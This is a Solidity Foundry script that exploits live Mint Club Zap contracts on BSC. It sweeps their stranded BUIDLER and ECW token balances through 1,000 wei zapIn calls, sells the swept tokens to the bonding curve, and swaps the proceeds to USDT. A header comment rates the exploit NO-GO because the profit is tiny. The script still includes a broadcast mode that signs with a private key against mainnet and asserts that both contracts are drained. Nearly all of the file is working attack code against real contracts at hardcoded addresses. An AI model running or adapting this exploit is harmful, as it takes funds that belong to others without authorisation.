// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

/// Minimal no-dependency cheatcode interface (no forge-std vendored).
interface Vm {
    function envOr(string calldata name, uint256 defaultValue) external view returns (uint256);
    function envUint(string calldata name) external view returns (uint256);
    function envString(string calldata name) external view returns (string memory);
    function addr(uint256 privateKey) external view returns (address);
    function createSelectFork(string calldata urlOrAlias) external returns (uint256);
    function deal(address who, uint256 newBalance) external;
    function startPrank(address sender) external;
    function stopPrank() external;
    function startBroadcast(uint256 privateKey) external;
    function stopBroadcast() external;
}

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}
interface IBond {
    function sell(address tokenAddress, uint256 tokenAmount, uint256 minRefund, address beneficiary) external;
}
interface IZap {
    function zapIn(address from, address to, uint256 amount, uint256 minAmountOut, address beneficiary) external;
}
interface IRouter {
    function swapExactETHForTokens(uint amountOutMin, address[] calldata path, address to, uint256 deadline) external payable returns (uint[] memory amounts);
    function swapExactTokensForTokens(uint amountIn, uint amountOutMin, address[] calldata path, address to, uint256 deadline) external returns (uint[] memory amounts);
}

/// EX-364 — Mint Club V1 (BSC) permissionless sweep of stranded Zap token balances.
///
/// VERDICT: NO-GO (category no_go). The vulnerability is LIVE and fork-proven at BSC
/// block 142303103 (2026-12-30T04:23:14Z): MintClubZapV2 holds 550 BUIDLER and ZapV5
/// holds 250 ECW. Sweeping both via 1,000 wei MINT buys returns 817,278.688043784494467034
/// MINT from the bonding curves, worth ~$0.0637 gross / ~$0.0333 net on BSC after gas and
/// swaps. Far below the $5 floor, one-shot, and negative after any ETH<->BSC bridge.
///
/// Env: DRY_RUN (default 1), PRIVATE_KEY (broadcast only; never set for dry-run),
///      RPC_URL (used by forge script), CONFIRM_BROADCAST / ACKNOWLEDGE_NO_GO (run.sh).
contract EX364MintClubSweep {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    address constant BOND = 0x8BBac0C7583Cc146244a18863E708bFFbbF19975;
    address constant MINT = 0x1f3Af095CDa17d63cad238358837321e95FC5915;
    address constant ZAPV2 = 0x5d1f0031eC952761294D6326A41f123AE7785546;
    address constant ZAPV5 = 0x35A358F72024ac7ca040CAAE314296E5377E6157;
    address constant BUIDLER = 0x5b46362b26B97c7acC40e5FFF67B502b4f247653;
    address constant ECW = 0xD5612b54A7Ce0e463fc394692c55858b1fDE6F18;
    address constant WBNB = 0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c;
    address constant USDT = 0x55d398326f99059fF775485246999027B3197955;
    address constant ROUTER = 0x10ED43C718714eb63d5aA57B78B54704E256024E;

    bytes32 constant BOND_CODEHASH = 0x946bC06cd45f7CfEB985602544793893d6F107e156b9e085c6c4c8c3a8e79efb;
    bytes32 constant ZAPV2_CODEHASH = 0xd7e4d5D562a94b6aE8ca9c1E255Fe194Ca3C3097fb7177a02cb942c3605f5708;
    bytes32 constant ZAPV5_CODEHASH = 0x4CA8d991732242Cc252adA7369A5Ded7e5C64B76d3769ed4c2f17975908294d0;
    uint256 constant EXPECTED_BUIDLER = 550000000000000000000;
    uint256 constant EXPECTED_ECW = 250000000000000000000;
    uint256 constant BUY_WEI = 1000;
    uint256 constant ACQUIRE_BNB = 0.00001 ether;

    event SweepRun(address indexed actor, bool dryRun, uint256 buidlerSwept, uint256 ecwSwept, uint256 mintReceived, uint256 usdtReceived);

    receive() external payable {}

    function run() external {
        bool dryRun = vm.envOr("DRY_RUN", uint256(1)) != 0;
        address actor;
        if (dryRun) {
            require(vm.envOr("PRIVATE_KEY", uint256(0)) == 0, "DRY_RUN=1: do not set PRIVATE_KEY");
            vm.createSelectFork(vm.envString("RPC_URL"));
            require(block.chainid == 56, "chain != 56");
            actor = address(0x000000000000000000000000000000000000bEEF);
            vm.deal(actor, 1 ether);
            _preflight();
            vm.startPrank(actor);
            _run(actor, true);
            vm.stopPrank();
        } else {
            uint256 pk = vm.envUint("PRIVATE_KEY");
            require(pk != 0, "PRIVATE_KEY required");
            require(block.chainid == 56, "chain != 56");
            actor = vm.addr(pk);
            _preflight();
            vm.startBroadcast(pk);
            _run(actor, false);
            vm.stopBroadcast();
        }
    }

    function _preflight() internal view {
        require(address(BOND).code.length > 0 && keccak256(address(BOND).code) == BOND_CODEHASH, "BOND codehash changed");
        require(address(ZAPV2).code.length > 0 && keccak256(address(ZAPV2).code) == ZAPV2_CODEHASH, "ZAPV2 codehash changed");
        require(address(ZAPV5).code.length > 0 && keccak256(address(ZAPV5).code) == ZAPV5_CODEHASH, "ZAPV5 codehash changed");
        require(IERC20(BUIDLER).balanceOf(ZAPV2) == EXPECTED_BUIDLER, "ZapV2 BUIDLER balance changed");
        require(IERC20(ECW).balanceOf(ZAPV5) == EXPECTED_ECW, "ZapV5 ECW balance changed");
    }

    function _run(address actor, bool dryRun) internal {
        uint256 mintBefore = IERC20(MINT).balanceOf(actor);
        if (mintBefore < BUY_WEI * 2) {
            address[] memory p = new address[](2);
            p[0] = WBNB; p[1] = MINT;
            IRouter(ROUTER).swapExactETHForTokens{value: ACQUIRE_BNB}(0, p, actor, block.timestamp);
        }
        IERC20(MINT).approve(ZAPV2, BUY_WEI);
        IZap(ZAPV2).zapIn(MINT, BUIDLER, BUY_WEI, 0, address(0));
        uint256 b = IERC20(BUIDLER).balanceOf(actor);
        require(b >= EXPECTED_BUIDLER, "BUIDLER not swept");
        IERC20(BUIDLER).approve(BOND, b);
        IBond(BOND).sell(BUIDLER, b, 0, address(0));

        IERC20(MINT).approve(ZAPV5, BUY_WEI);
        IZap(ZAPV5).zapIn(MINT, ECW, BUY_WEI, 0, address(0));
        uint256 e = IERC20(ECW).balanceOf(actor);
        require(e >= EXPECTED_ECW, "ECW not swept");
        IERC20(ECW).approve(BOND, e);
        IBond(BOND).sell(ECW, e, 0, address(0));

        uint256 mintAll = IERC20(MINT).balanceOf(actor);
        require(mintAll > mintBefore + 800000e18, "unexpected MINT profit");
        IERC20(MINT).approve(ROUTER, mintAll);
        address[] memory p2 = new address[](3);
        p2[0] = MINT; p2[1] = WBNB; p2[2] = USDT;
        uint256[] memory out = IRouter(ROUTER).swapExactTokensForTokens(mintAll, 0, p2, actor, block.timestamp);
        require(IERC20(BUIDLER).balanceOf(ZAPV2) < 2, "ZapV2 not drained");
        require(IERC20(ECW).balanceOf(ZAPV5) < 2, "ZapV5 not drained");
        emit SweepRun(actor, dryRun, b, e, mintAll - mintBefore, out[out.length - 1]);
    }
}
